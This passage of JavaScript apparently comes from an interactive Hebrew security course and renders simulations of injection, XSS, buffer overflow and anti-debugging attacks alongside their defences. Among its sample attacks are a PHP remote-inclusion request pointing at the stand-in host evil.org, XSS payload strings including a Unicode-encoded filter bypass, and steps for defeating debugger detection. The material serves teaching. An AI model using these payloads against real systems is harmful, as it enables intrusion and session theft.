const v = document.getElementById('mini42-view');
if (!v) return;
v.innerHTML = `
<div class="grid grid-cols-1 md:grid-cols-12 gap-3 items-center">
<div class="md:col-span-7 bg-slate-900 text-slate-100 p-3.5 rounded-2xl font-mono text-xs space-y-2" dir="ltr">
<div class="text-[10px] text-amber-300 font-sans font-bold" dir="rtl">🌳 עץ פיענוח התנאי הלוגי ב-SQL (קדימות AND לפני OR):</div>
<div class="p-2 rounded-lg bg-slate-800 border border-slate-700">
SELECT Salary FROM Salary_Table WHERE<br>
&nbsp;&nbsp;<span class="text-slate-400">(Employee_No = 123 AND Salary_Date = '2026-01-01')</span> <span class="text-rose-400 font-bold">[FALSE לשאר העובדים]</span><br>
&nbsp;&nbsp;<span class="text-amber-400 font-black">OR (${cur.expr})</span> <span class="text-emerald-400 font-black">[TRUE תמיד!]</span>
</div>
<div class="text-[11px] text-emerald-300 font-sans" dir="rtl">💡 ${cur.desc} &larr; <code>FALSE OR TRUE = TRUE</code> לכל שורה בטבלה!</div>
</div>
<div class="md:col-span-5 bg-rose-50 p-3 rounded-2xl border-2 border-rose-300 text-xs">
<div class="font-black text-rose-950 mb-1.5">💰 תוצאת השאילתה (כל הטבלה דולפת!):</div>
<div class="space-y-1 font-mono text-[11px]" dir="ltr">
<div class="flex justify-between bg-white px-2.5 py-1 rounded border border-rose-200"><span>Emp #123 (Bob)</span><strong class="text-rose-700">$18,500</strong></div>
<div class="flex justify-between bg-white px-2.5 py-1 rounded border border-rose-200"><span>Emp #101 (CEO Alice)</span><strong class="text-rose-700">$64,000</strong></div>
<div class="flex justify-between bg-white px-2.5 py-1 rounded border border-rose-200"><span>Emp #204 (VP Dana)</span><strong class="text-rose-700">$49,200</strong></div>
</div>
</div>
</div>`;
}
function sim64c_mode(m) {
const mapBtn = { 'php_vuln': '1', 'internal_src': '2', 'safe_ctx': '3' };
['1', '2', '3'].forEach(n => {
const b = document.getElementById('sim64c-btn-' + n);
if (b) b.className = (mapBtn[m] === n) ? 'mini-btn bg-indigo-600 text-white shadow-xs' : 'mini-btn bg-white text-indigo-900 border-indigo-200 hover:bg-indigo-50';
});
const v = document.getElementById('sim64c-view');
if (!v) return;
if (m === 'php_vuln') {
v.innerHTML = `
<div class="grid grid-cols-1 md:grid-cols-2 gap-3 text-xs">
<div class="p-3 rounded-xl bg-slate-900 text-slate-200 font-mono space-y-1.5" dir="ltr">
<div class="text-rose-400 font-bold">// Vulnerable PHP Component:</div>
<div>include $path . 'pref.php';</div>
<div class="text-amber-300 mt-1">// Attacker HTTP Request:</div>
<div>GET /calendar.php?<strong class="text-rose-400">path=http://evil.org/shell.txt?</strong></div>
</div>
<div class="p-3 rounded-xl bg-rose-50 border border-rose-300 text-rose-950 space-y-1">
<strong class="block">1. החדרת קוד (Code Injection) דרך חולשות ב-PHP:</strong>
<p>התוקף מנצל חולשות ב-<code>PHP</code> כדי לדרוס משתני מערכת או משתנים גלובליים (כגון <code>$path</code>) דרך פרמטרי הבקשה, וגורם לשרת לטעון ולהריץ קוד ופקודות של התוקף מרחוק!</p>
</div>
</div>`;
} else if (m === 'internal_src') {
v.innerHTML = `
<div class="grid grid-cols-1 md:grid-cols-3 gap-2.5 text-xs items-center">
<div class="p-3 rounded-xl bg-amber-50 border border-amber-300 text-center">
<strong class="text-amber-950 block">שלב א': רישום ראשוני</strong>
<span class="font-mono text-[11px]">שם משתמש נשמר במסד פנימי</span>
</div>
<div class="p-3 rounded-xl bg-rose-50 border border-rose-300 text-center">
<strong class="text-rose-950 block">שלב ב': אמון עיוור במקור פנימי</strong>
<span class="text-[11px]">רכיב פנימי שני שולף את הנתון ללא סינון</span>
</div>
<div class="p-3 rounded-xl bg-rose-100 border-2 border-rose-400 text-center">
<strong class="text-rose-950 block">שלב ג': הזרקה מסדר שני 💥</strong>
<span class="text-[11px]">הנתון הפנימי מפעיל מתקפת החדרה בשרת!</span>
</div>
</div>
<p class="text-xs text-slate-700 mt-2"><strong>הלקח:</strong> לעולם אין לסמוך על קלט ללא בדיקה, <strong>גם אם הוא מגיע ממקור פנימי בטוח לכאורה</strong>!</p>`;
} else {
v.innerHTML = `
<div class="p-3.5 rounded-xl bg-emerald-50 border-2 border-emerald-400 text-emerald-950 text-xs space-y-1.5">
<strong class="text-sm block">🛡️ 3. כלל הזהב ההנדסי מול שלושת סוגי ההחדרה (Command, SQL ו-Code Injection):</strong>
<p>רוב רובן של התקפות ההחדרה יימנע אם נקפיד על שלושת העקרונות: (1) <strong>לסנן ולאמת כל קלט</strong> בפונקציית שירות; (2) <strong>לא לסמוך על קלט גם אם הוא מגיע ממקור פנימי בטוח לכאורה</strong>; ו-(3) <strong>תמיד לוודא שהקלט מגיע במבנה ובהקשר המצופים</strong> (ולחסום גישה ישירה לקובצי עזר בשרת).</p>
</div>`;
}
}
function mini52_mode(m) {
const bA = document.getElementById('mini52-btn-ascii');
const bU = document.getElementById('mini52-btn-uni');
const bC = document.getElementById('mini52-btn-can');
[bA, bU, bC].forEach(b => {
if (b) b.className = 'mini-btn bg-white text-slate-700 border border-emerald-200 hover:bg-emerald-50';
});
const v = document.getElementById('mini52-view');
if (!v) return;
if (m === 'ascii') {
if (bA) bA.className = 'mini-btn bg-amber-600 text-white';
v.innerHTML = `
<div class="grid grid-cols-1 md:grid-cols-3 gap-2.5 text-xs items-center">
<div class="p-3 rounded-xl bg-slate-900 text-amber-300 font-mono text-center" dir="ltr">Input (ASCII):<br>&lt;script&gt; (0x3C 73 63...)</div>
<div class="p-3 rounded-xl bg-emerald-50 border border-emerald-300 text-emerald-950 text-center font-bold">מסנן מחפש "&lt;script&gt;" &rarr; מזהה וחוסם ✓</div>
<div class="p-3 rounded-xl bg-slate-50 border border-slate-200 text-slate-700 text-center">הייצוג הרגיל נתפס, אך מה יקרה בייצוג שקול?</div>
</div>`;
} else if (m === 'unicode') {
if (bU) bU.className = 'mini-btn bg-rose-600 text-white';
v.innerHTML = `
<div class="grid grid-cols-1 md:grid-cols-3 gap-2.5 text-xs items-center">
<div class="p-3 rounded-xl bg-slate-900 text-rose-300 font-mono text-center" dir="ltr">Input (UNICODE / Entity):<br>\\u003cscript\\u003e / &amp;#60;script&amp;#62;</div>
<div class="p-3 rounded-xl bg-amber-50 border border-amber-300 text-amber-950 text-center font-bold">מסנן נאיבי מחפש "&lt;" &rarr; לא מוצא ומאשר! ⚠️</div>
<div class="p-3 rounded-xl bg-rose-100 border-2 border-rose-400 text-rose-950 text-center font-black">הדפדפן מפענח את הייצוג השקול ומריץ XSS! 💥</div>
</div>`;
} else {
if (bC) bC.className = 'mini-btn bg-emerald-600 text-white';
v.innerHTML = `
<div class="grid grid-cols-1 md:grid-cols-3 gap-2.5 text-xs items-center">
<div class="p-3 rounded-xl bg-teal-50 border border-teal-300 text-teal-950 text-center font-bold">שלב 1: קנוניקליזציה<br><span class="font-mono text-[10px]" dir="ltr">\\u003c &rarr; &lt;</span></div>
<div class="p-3 rounded-xl bg-emerald-50 border border-emerald-300 text-emerald-950 text-center font-bold">שלב 2: בדיקת הסינון על הייצוג היחיד והחד-משמעי</div>
<div class="p-3 rounded-xl bg-emerald-100 border-2 border-emerald-500 text-emerald-950 text-center font-black">שלב 3: חסימה מלאה של כל הייצוגים השקולים! 🛡️</div>
</div>`;
}
}
function mini61_run(mode) {
const bQa = document.getElementById('mini61-btn-qa');
const bPen = document.getElementById('mini61-btn-pen');
const bFix = document.getElementById('mini61-btn-fix');
[bQa, bPen, bFix].forEach(b => {
if (b) b.className = 'px-3.5 py-2 rounded-xl text-xs font-bold bg-white text-slate-700 border border-emerald-200 hover:bg-emerald-50 cursor-pointer transition';
});
const box = document.getElementById('mini61-box');
if (!box) return;
if (mode === 'qa') {
if (bQa) bQa.className = 'px-3.5 py-2 rounded-xl text-xs font-black bg-indigo-600 text-white border border-indigo-700 cursor-pointer transition shadow-xs';
box.innerHTML = `
<div class="grid grid-cols-1 md:grid-cols-3 gap-3 text-xs items-center">
<div class="p-3 rounded-xl bg-slate-50 border border-slate-300 text-center">
<strong class="block text-slate-800">🌍 שרת יבשת א' (מקור)</strong>
<div class="font-mono text-sm font-black text-slate-400 mt-1">החשבון נמחק (0 זהב)</div>
</div>
<div class="p-3 rounded-xl bg-emerald-50 border border-emerald-300 text-center font-bold text-emerald-900">
✈️ העברה תקינה ברשת<br><span class="text-[10px] font-normal">צוות הבדיקה (Testers) בודק התנהגות סבירה</span>
</div>
<div class="p-3 rounded-xl bg-emerald-100 border-2 border-emerald-400 text-center">
<strong class="block text-emerald-950">🌍 שרת יבשת ב' (יעד)</strong>
<div class="font-mono text-sm font-black text-emerald-700 mt-1">חשבון יחיד פעיל (10,000 זהב) ✓</div>
</div>
</div>`;
} else if (mode === 'pentest') {
if (bPen) bPen.className = 'px-3.5 py-2 rounded-xl text-xs font-black bg-rose-600 text-white border border-rose-700 cursor-pointer transition shadow-xs';
box.innerHTML = `
<div class="grid grid-cols-1 md:grid-cols-3 gap-3 text-xs items-center">
<div class="p-3 rounded-xl bg-rose-100 border-2 border-rose-400 text-center">
<strong class="block text-rose-950">🌍 שרת יבשת א' (לא עודכן!)</strong>
<div class="font-mono text-sm font-black text-rose-700 mt-1">חשבון #1 פעיל (10,000 זהב)!</div>
</div>
<div class="p-3 rounded-xl bg-rose-600 text-white text-center font-black animate-pulse">
🔌 ניתוק כבל הרשת ואיתחול באמצע המעבר!<br><span class="text-[10px] font-normal">ניסוי "דברים משוגעים" של צוות החדירה</span>
</div>
<div class="p-3 rounded-xl bg-rose-100 border-2 border-rose-400 text-center">
<strong class="block text-rose-950">🌍 שרת יבשת ב' (כבר נוצר!)</strong>
<div class="font-mono text-sm font-black text-rose-700 mt-1">חשבון #2 כפול (10,000 זהב)!</div>
</div>
</div>
<div class="p-2.5 rounded-xl bg-rose-50 border border-rose-200 text-rose-950 text-xs mt-2">
💥 <strong>3 השלכות כלכליות הרסניות:</strong> (1) שוק שחור של מנויים; (2) שני החשבונות משתפים פעולה להשגת נקודות וכסף וירטואלי הנמכר בכסף אמיתי; (3) פגיעה בהנאת השחקנים, הרס מוניטין החברה ונטישת מיליוני מנויים חודשיים!
</div>`;
} else {
if (bFix) bFix.className = 'px-3.5 py-2 rounded-xl text-xs font-black bg-emerald-600 text-white border border-emerald-700 cursor-pointer transition shadow-xs';
box.innerHTML = `
<div class="grid grid-cols-1 md:grid-cols-3 gap-3 text-xs items-center">
<div class="p-3 rounded-xl bg-emerald-100 border-2 border-emerald-400 text-center">
<strong class="block text-emerald-950">🌍 שרת יבשת א' (שוחזר ב-Rollback)</strong>
<div class="font-mono text-sm font-black text-emerald-700 mt-1">חשבון יחיד פעיל (10,000 זהב) ✓</div>
</div>
<div class="p-3 rounded-xl bg-teal-50 border border-teal-300 text-center font-bold text-teal-950">
🛡️ טרנזקציה אטומית (Two-Phase Commit)<br><span class="text-[10px] font-normal">ניתוק כבל מבטל את ההעברה בשני השרתים</span>
</div>
<div class="p-3 rounded-xl bg-slate-50 border border-slate-300 text-center">
<strong class="block text-slate-700">🌍 שרת יבשת ב' (בוטל)</strong>
<div class="font-mono text-sm font-black text-slate-400 mt-1">אין חשבון כפול (0) ✓</div>
</div>
</div>`;
}
}
function mini71_step(r) {
const p1 = document.getElementById('mini71-panel');
const p2 = document.getElementById('sim67b-panel');
const b1 = document.getElementById('mini71-btn-1');
const b2 = document.getElementById('mini71-btn-2');
const b3 = document.getElementById('mini71-btn-3');
const b4 = document.getElementById('mini71-btn-4');
if (r === 1 || r === 2) {
if (b1) b1.className = (r === 1) ? 'mini-btn bg-purple-600 text-white shadow-xs' : 'mini-btn bg-white text-purple-900 border-purple-300 hover:bg-purple-50';
if (b2) b2.className = (r === 2) ? 'mini-btn bg-purple-600 text-white shadow-xs' : 'mini-btn bg-white text-purple-900 border-purple-300 hover:bg-purple-50';
if (p1) {
if (r === 1) {
p1.innerHTML = `
<div class="grid grid-cols-1 md:grid-cols-3 gap-3 text-xs items-center">
<div class="p-3 rounded-xl bg-slate-900 text-purple-300 font-mono text-center" dir="ltr">
PEB Structure:<br><strong class="text-rose-400">BeingDebugged = TRUE (1)</strong>
</div>
<div class="p-3 rounded-xl bg-purple-50 border border-purple-300 text-purple-950 text-center font-bold">
מהלך המתכנת המתוחכם:<br>לא עוצר את התוכנית (כדי לא לחשוף את מיקום הבדיקה!)
</div>
<div class="p-3 rounded-xl bg-amber-100 border-2 border-amber-400 text-amber-950 text-center font-black">
מפעיל קוד שגוי במכוון המבצע "דברים משוגעים" לבלבול התוקף! 🌀
</div>
</div>`;
} else {
p1.innerHTML = `
<div class="grid grid-cols-1 md:grid-cols-3 gap-3 text-xs items-center">
<div class="p-3 rounded-xl bg-slate-900 text-emerald-300 font-mono text-center" dir="ltr">
Attacker Patches PEB:<br><strong class="text-emerald-400">BeingDebugged = FALSE (0)</strong>
</div>
<div class="p-3 rounded-xl bg-rose-50 border border-rose-300 text-rose-950 text-center font-bold">
תגובת התוקף:<br>מוצא את דרכו אל ה-PEB בזיכרון ומשנה את הדגל ל-FALSE!
</div>
<div class="p-3 rounded-xl bg-emerald-100 border-2 border-emerald-400 text-emerald-950 text-center font-black">
התוכנית חושבת שאינה תחת Debugger ומריצה את הקוד האמיתי! 🎯
</div>
</div>`;
}
}
}
if (r === 3 || r === 4) {
if (b3) b3.className = (r === 3) ? 'mini-btn bg-indigo-600 text-white shadow-xs' : 'mini-btn bg-white text-indigo-900 border-indigo-300 hover:bg-indigo-50';
if (b4) b4.className = (r === 4) ? 'mini-btn bg-indigo-600 text-white shadow-xs' : 'mini-btn bg-white text-indigo-900 border-indigo-300 hover:bg-indigo-50';
if (p2) {
if (r === 3) {
p2.innerHTML = `
<div class="grid grid-cols-1 md:grid-cols-3 gap-3 text-xs items-center">
<div class="p-3 rounded-xl bg-slate-900 text-amber-300 font-mono text-center" dir="ltr">
1. Program throws:<br><strong class="text-rose-400">Exception: Divide by Zero</strong>
</div>
<div class="p-3 rounded-xl bg-rose-50 border-2 border-rose-400 text-rose-950 text-center font-bold">
2. ה-Debugger תופס את החריגה ראשון!<br><span class="text-[10px]">הפונקציה המטפלת בחריגות בתוכנית <strong>לא נקראת!</strong></span>
</div>
<div class="p-3 rounded-xl bg-indigo-100 border-2 border-indigo-400 text-indigo-950 text-center font-black">
3. התוכנית מזהה שהפונקציה המטפלת לא נקראה &rarr; יש Debugger! 🚨
</div>
</div>`;
} else {
p2.innerHTML = `
<div class="grid grid-cols-1 md:grid-cols-3 gap-3 text-xs items-center">
<div class="p-3 rounded-xl bg-slate-900 text-emerald-300 font-mono text-center" dir="ltr">
1. Debugger intercepts:<br><strong class="text-emerald-400">ContinueDebugEvent(DBG_EXCEPTION_NOT_HANDLED)</strong>
</div>
<div class="p-3 rounded-xl bg-emerald-50 border border-emerald-300 text-emerald-950 text-center font-bold">
2. החריגה מועברת הלאה אל התוכנית!<br><span class="text-[10px]">הפונקציה המטפלת בחריגות של התוכנית נקראת כרגיל</span>
</div>
<div class="p-3 rounded-xl bg-emerald-100 border-2 border-emerald-500 text-emerald-950 text-center font-black">
3. בדיקת ה-Anti-Debugging נעקפת בהצלחה! 🎯
</div>
</div>`;
}
}
}
}
/* Upgraded Deep Sim 1 (dmitm_run): 100% Chapter 6 HTTP BOF & Client Validation Bypass */
function dmitm_run(mode) {
['legit', 'tamper', 'dns'].forEach(m => {
const b = document.getElementById('dmitm-btn-' + m);
if (b) {
b.className = (m === mode)
? 'p-3 rounded-2xl font-bold border-2 transition cursor-pointer bg-emerald-600 text-white border-emerald-700 shadow-xs text-right'
: 'p-3 rounded-2xl font-bold border-2 transition cursor-pointer bg-white text-slate-800 border-emerald-200 hover:bg-emerald-50 text-right';
}
});
const atkNode = document.getElementById('dmitm-node-attacker');
const pathMitm = document.getElementById('dmitm-path-mitm');
const pktBox = document.getElementById('dmitm-pkt-box');
const pktTxt = document.getElementById('dmitm-pkt-txt');
const urlTxt = document.getElementById('dmitm-browser-url');
const srvStatus = document.getElementById('dmitm-srv-status');
const atkRole = document.getElementById('dmitm-atk-role');
const atkPayload = document.getElementById('dmitm-atk-payload');
const expTitle = document.getElementById('dmitm-exp-title');
const expBadge = document.getElementById('dmitm-exp-badge');
const expBody = document.getElementById('dmitm-exp-body');
if (mode === 'legit') {
if (atkNode) atkNode.setAttribute('opacity', '0.35');
if (pathMitm) pathMitm.setAttribute('opacity', '0.2');
if (pktBox) pktBox.setAttribute('fill', '#059669');
if (pktTxt) pktTxt.textContent = 'GET /user=Alice (Len:5)';
if (urlTxt) urlTxt.textContent = 'http://webserver.local/login';
if (srvStatus) srvStatus.textContent = 'בדיקת גבולות בשרת: תקין ✓';
if (atkRole) atkRole.textContent = 'ללא שינוי פרמטרים בתווך';
if (atkPayload) atkPayload.textContent = 'הבקשה עוברת כמות שהיא';
if (expTitle) expTitle.textContent = '🛡️ תרחיש 1: בדיקת תקינות בלקוח + אימות חוזר ב-Web-Server';
if (expBadge) { expBadge.textContent = 'השרת מוגן ✓'; expBadge.className = 'px-2.5 py-0.5 rounded-full text-xs font-bold bg-emerald-100 text-emerald-900 border border-emerald-300'; }
if (expBody) expBody.innerHTML = 'תוכנית הלקוח בודקת את הקלט ושולחת בקשת HTTP תקינה. ה-<code>Web-server</code> <strong>אינו סומך על כך שהלקוח בדק את הנתונים</strong>, אלא מבצע בעצמו את הבדיקות הנדרשות על אופי ואורך הפרמטרים לפני העתקתם לחוצץ במחסנית.';
} else if (mode === 'tamper') {
if (atkNode) atkNode.setAttribute('opacity', '1');
if (pathMitm) pathMitm.setAttribute('opacity', '1');
if (pktBox) pktBox.setAttribute('fill', '#e11d48');
if (pktTxt) pktTxt.textContent = 'GET /user=AAAA... (256B!)';
if (urlTxt) urlTxt.textContent = 'http://webserver.local/login';
if (srvStatus) srvStatus.textContent = 'גלישת חוצץ! ה-Web-Server נפל 💥';
if (atkRole) atkRole.textContent = 'משנה פרמטרים לאחר בדיקת הלקוח!';
if (atkPayload) atkPayload.textContent = 'מחליף "Alice" ב-256 תווי A';
if (expTitle) expTitle.textContent = '✂️ תרחיש 2: שינוי פרמטרי HTTP לאחר בדיקת הלקוח בדרכם לשרת (נפילת ה-Web-Server)';
if (expBadge) { expBadge.textContent = 'קריסת Web-Server!'; expBadge.className = 'px-2.5 py-0.5 rounded-full text-xs font-bold bg-amber-100 text-amber-900 border border-amber-300'; }
if (expBody) expBody.innerHTML = 'גם אם תוכנית הלקוח מבצעת את כל הבדיקות הנדרשות על אופי הקלט, <strong>התוקף משנה את הפרמטרים לאחר הבדיקה, בדרכם לשרת</strong>! מכיוון שה-<code>Web-server</code> סמך על הנתונים מהלקוח ולא בדק אותם בעצמו, הפרמטר הארוך דורס את המחסנית ובמקרה הטוב ה-<code>Web-server</code> נופל!';
} else {
if (atkNode) atkNode.setAttribute('opacity', '1');
if (pathMitm) pathMitm.setAttribute('opacity', '1');
if (pktBox) pktBox.setAttribute('fill', '#881337');
if (pktTxt) pktTxt.textContent = '[NOPs][Shellcode][RetAddr]';
if (urlTxt) urlTxt.textContent = 'עקיפת ממשק הלקוח ישירות לשרת!';
if (srvStatus) srvStatus.textContent = 'הרצת תוכנית זדונית כ-Root! 🚨';
if (atkRole) atkRole.textContent = 'עוקף את הלקוח ושולח Shellcode!';
if (atkPayload) atkPayload.textContent = 'דורס כתובת חזרה ב-Web-Server';
if (expTitle) expTitle.textContent = '💀 תרחיש 3: "עקיפת" ה-Web-Server/הלקוח והרצת תוכנית זדונית מרחוק (המקרה הגרוע!)';
if (expBadge) { expBadge.textContent = 'השתלטות מרחוק (RCE)!'; expBadge.className = 'px-2.5 py-0.5 rounded-full text-xs font-bold bg-rose-100 text-rose-900 border border-rose-300'; }
if (expBody) expBody.innerHTML = 'במקרה הגרוע, התוקף שולח בפרמטרים השגויים בפרוטוקול <code>http</code> מטען מתוכנן היטב (מגלשת <code>NOPs</code>, <code>Shellcode</code> וכתובת חזרה דרוסה). כתוצאה מכך ה-<code>Web-server</code> אינו רק נופל, אלא <strong>מבצע תוכניות זדוניות שיכולות לגרום נזק רב</strong> (ובמיוחד אם הוא רץ תחת <code>Setuid</code> של <code>Root</code>)!';
}
}
/* Upgraded Deep Sim 2 (ddos_setMode): 100% Chapter 6 Memory Overflow Variants & Race/Deadlock DoS */
function ddos_setMode(mode) {
['dos', 'ddos', 'drdos', 'deadlock'].forEach(m => {
const b = document.getElementById('ddos-btn-' + m);
if (b) {
b.className = (m === mode)
? 'p-3 rounded-2xl font-bold border-2 transition cursor-pointer bg-emerald-600 text-white border-emerald-700 text-right'
: 'p-3 rounded-2xl font-bold border-2 transition cursor-pointer bg-white text-slate-800 border-emerald-200 hover:bg-emerald-50 text-right';
}
});
const cpuTxt = document.getElementById('ddos-cpu-txt');
const cpuBar = document.getElementById('ddos-cpu-bar');
const bwTxt = document.getElementById('ddos-bw-txt');
const bwBar = document.getElementById('ddos-bw-bar');
const lockTxt = document.getElementById('ddos-lock-txt');
const lockBar = document.getElementById('ddos-lock-bar');
const badge = document.getElementById('ddos-srv-badge');
const tip = document.getElementById('ddos-mitigation-tip');
const nodes = document.getElementById('ddos-visual-nodes');
const exp = document.getElementById('ddos-explain');
if (mode === 'dos') {
if (cpuTxt) cpuTxt.textContent = 'fgets(15) ✓ &rarr; sprintf(28) 💥';
if (cpuBar) { cpuBar.style.width = '95%'; cpuBar.className = 'h-full bg-rose-500 transition-all duration-300'; }
if (bwTxt) bwTxt.textContent = 'מחסנית הפונקציה (Stack)';
if (bwBar) { bwBar.style.width = '85%'; bwBar.className = 'h-full bg-amber-500 transition-all duration-300'; }
if (lockTxt) lockTxt.textContent = 'נדרסה כתובת החזרה בעיצוב הפלט!';
if (lockBar) { lockBar.style.width = '100%'; lockBar.className = 'h-full bg-rose-600 transition-all duration-300'; }
if (badge) { badge.textContent = 'גלישה באמצע ריצה!'; badge.className = 'px-2.5 py-0.5 rounded-full text-[11px] font-black bg-rose-100 text-rose-900'; }
if (tip) tip.innerHTML = '🛡️ <strong>הגנה:</strong> שימוש ב-<code>snprintf(buf, sizeof(buf), ...)</code> שבודקת את גודל חוצץ הפלט בכל נקודה בתוכנית!';
if (nodes) nodes.innerHTML = `
<div class="p-2.5 rounded-xl bg-emerald-50 border border-emerald-300"><strong>1. קליטה בטוחה</strong><br><code dir="ltr">fgets(inp, 16, stdin)</code><br>קורא עד 15 תווים בבטחה ✓</div>
<div class="p-2.5 rounded-xl bg-amber-50 border border-amber-300"><strong>2. עיבוד בהמשך הריצה</strong><br><code dir="ltr">sprintf(buf, "Val: %s", inp)</code><br>מצרף תחילית לתוך חוצץ קטן!</div>
<div class="p-2.5 rounded-xl bg-rose-100 border-2 border-rose-400"><strong>3. חריגה מחוצץ הפלט 💥</strong><br>המחרוזת המשולבת גולשת מ-<code>buf</code> ודורסת את המחסנית!</div>`;
if (exp) exp.innerHTML = '<strong>גלישת חוצץ באמצע ריצת התוכנית (<code>fgets</code> מול <code>sprintf</code>):</strong> הקלט נקרא כראוי על ידי הפונקציה הבטוחה <code>fgets(...)</code>, אך בהמשך כאשר מציגים אותו למסך באמצעות הפונקציה הלא-בטוחה <code>sprintf</code> חורגים מהמקום שהוקצה עבור מחרוזת הפלט!';
} else if (mode === 'ddos') {
if (cpuTxt) cpuTxt.textContent = 'malloc(sizeof(chunk_t))';
if (cpuBar) { cpuBar.style.width = '90%'; cpuBar.className = 'h-full bg-rose-500 transition-all duration-300'; }
if (bwTxt) bwTxt.textContent = 'אזור הערימה (Heap Memory)';
if (bwBar) { bwBar.style.width = '90%'; bwBar.className = 'h-full bg-indigo-500 transition-all duration-300'; }
if (lockTxt) lockTxt.textContent = 'נדרס מצביע הפונקציה next->process!';
if (lockBar) { lockBar.style.width = '100%'; lockBar.className = 'h-full bg-rose-600 transition-all duration-300'; }
if (badge) { badge.textContent = 'Heap Overflow!'; badge.className = 'px-2.5 py-0.5 rounded-full text-[11px] font-black bg-rose-100 text-rose-900'; }
if (tip) tip.innerHTML = '🛡️ <strong>הגנה ב-Heap:</strong> בדיקת גבולות לפני כתיבה ל-<code>next-&gt;inp</code>, אקראיות הקצאות ב-Heap ובדיקת שלמות מבני הניהול.';
if (nodes) nodes.innerHTML = `
<div class="p-2.5 rounded-xl bg-indigo-50 border border-indigo-300"><strong>1. מבנה ב-Heap</strong><br><code dir="ltr">char inp[64];</code><br><code dir="ltr">void (*process)(char*);</code></div>
<div class="p-2.5 rounded-xl bg-rose-50 border border-rose-300"><strong>2. גלישה מ-inp[64]</strong><br><code dir="ltr">gets(next-&gt;inp)</code><br>64 בתי Shellcode + 4 בתי כתובת</div>
<div class="p-2.5 rounded-xl bg-rose-100 border-2 border-rose-400"><strong>3. חטיפת המצביע 💥</strong><br><code dir="ltr">next-&gt;process(next-&gt;inp)</code><br>קופץ ל-Shellcode במקום ל-<code>showlen</code>!</div>`;
if (exp) exp.innerHTML = '<strong>גלישת חוצץ בערימה (Heap Overflow):</strong> ב-Heap אין כתובת חזרה ישירה של פונקציה, אך כאשר מבנה נתונים דינמי (<code>struct chunk</code>) מכיל חוצץ <code>inp[64]</code> ומיד אחריו מצביע לפונקציה <code>process</code>, גלישה מהחוצץ דורסת את מצביע הפונקציה כך שיצביע ל-<code>Shellcode</code>!';
} else if (mode === 'drdos') {
if (cpuTxt) cpuTxt.textContent = 'Global struct chunk (0x08049740)';
if (cpuBar) { cpuBar.style.width = '88%'; cpuBar.className = 'h-full bg-rose-500 transition-all duration-300'; }
if (bwTxt) bwTxt.textContent = 'אזור הנתונים הגלובליים (Static/Global)';
if (bwBar) { bwBar.style.width = '88%'; bwBar.className = 'h-full bg-purple-500 transition-all duration-300'; }
if (lockTxt) lockTxt.textContent = 'דריסת מצביע פונקציה / טבלת GOT!';
if (lockBar) { lockBar.style.width = '100%'; lockBar.className = 'h-full bg-rose-600 transition-all duration-300'; }
if (badge) { badge.textContent = 'Global Data Overflow!'; badge.className = 'px-2.5 py-0.5 rounded-full text-[11px] font-black bg-rose-100 text-rose-900'; }
if (tip) tip.innerHTML = '🛡️ <strong>הגנה:</strong> הצבת <strong>דפי הגנה (Guard Pages)</strong> בין אזור הנתונים הגלובליים לבין טבלאות ניהול רגישות כגון ה-GOT!';
if (nodes) nodes.innerHTML = `
<div class="p-2.5 rounded-xl bg-purple-50 border border-purple-300"><strong>1. כתובת קבועה בזיכרון</strong><br>משתנים גלובליים יושבים מעל קוד התוכנית במיקום קבוע וידוע</div>
<div class="p-2.5 rounded-xl bg-rose-50 border border-rose-300"><strong>2. גלישה מחוצץ גלובלי</strong><br><code dir="ltr">gets(chunk.inp)</code><br>דורסת את <code>chunk.process</code> או טבלאות סמוכות</div>
<div class="p-2.5 rounded-xl bg-rose-100 border-2 border-rose-400"><strong>3. דריסת GOT / Destructors 💥</strong><br>חטיפת קריאות לפונקציות ספרייה דינמיות!</div>`;
if (exp) exp.innerHTML = '<strong>גלישה באזור הנתונים הגלובליים (Global Data Area Overflow):</strong> משתנים גלובליים/סטטיים יושבים בכתובות קבועות בזיכרון. גלישה מחוצץ גלובלי דורסת מצביעי פונקציות סמוכים או טבלאות ניהול כגון טבלת ההיסטים הגלובלית (<code>GOT</code>). הצבת <strong>Guard Pages</strong> בולמת גלישה בין מקטעים!';
} else {
if (cpuTxt) cpuTxt.textContent = 'Race Condition / Deadlock';
if (cpuBar) { cpuBar.style.width = '100%'; cpuBar.className = 'h-full bg-rose-600 transition-all duration-300'; }
if (bwTxt) bwTxt.textContent = 'תהליכים ומשאבים משותפים';
if (bwBar) { bwBar.style.width = '95%'; bwBar.className = 'h-full bg-rose-500 transition-all duration-300'; }
if (lockTxt) lockTxt.textContent = 'קיפאון מוחלט (Deadlock = DoS!)';
if (lockBar) { lockBar.style.width = '100%'; lockBar.className = 'h-full bg-rose-600 transition-all duration-300'; }
if (badge) { badge.textContent = 'מניעת שירות (DoS)!'; badge.className = 'px-2.5 py-0.5 rounded-full text-[11px] font-black bg-rose-100 text-rose-900'; }
if (tip) tip.innerHTML = '🛡️ <strong>הגנה:</strong> טיפול קפדני ב-<code>race conditions</code>, סדר נעילה אחיד למניעת <code>deadlocks</code>, ויצירה אטומית של קובצי נעילה (<code>O_CREAT|O_EXCL</code>).';
if (nodes) nodes.innerHTML = `
<div class="p-2.5 rounded-xl bg-amber-50 border border-amber-300"><strong>1. תנאי מרוץ (Race Condition)</strong><br>גישה מקבילית לא מסונכרנת לזיכרון משותף או לקובץ זמני (TOCTOU)</div>
<div class="p-2.5 rounded-xl bg-rose-50 border border-rose-300"><strong>2. קיפאון (Deadlock)</strong><br>תהליך א' מחזיק משאב 1 וממתין ל-2; תהליך ב' מחזיק 2 וממתין ל-1</div>
<div class="p-2.5 rounded-xl bg-rose-100 border-2 border-rose-400"><strong>3. התקפת מניעת שירות (DoS) 💥</strong><br>התוקף מנצל מצבים שלא טופלו כדי להשבית את השירות!</div>`;
if (exp) exp.innerHTML = '<strong>ניצול Race Conditions ו-Deadlocks למניעת שירות (DoS):</strong> כחלק מכתיבת קוד בטוח, חובה לטפל במצבי מרוץ (<code>race conditions</code>) ולמנוע קיפאון (<code>deadlocks</code>) – שכן תוקף יכול לנצל מצבים כאלו שלא טופלו כדי לבצע התקפת מניעת שירות!';
}
}
function stealCookie(msg) { return msg; }
function dxss_preset(num) {
const p = {
1: "<scr" + "ipt>stealCookie('SID=9981_AUTH')</scr" + "ipt>",
2: '<img src=x onerror="stealCookie(\'XSS via Image onerror!\')">',
3: "\\u003cscript\\u003estealCookie('UNICODE Equivalent XSS!')\\u003c/script\\u003e"
};
dxss_post(p[num] || p[1]);
}
function openCurrentTabQuestions(evt) {
const titles = {
'tab-bof': '1. גלישת חוצץ במחסנית והגנות',
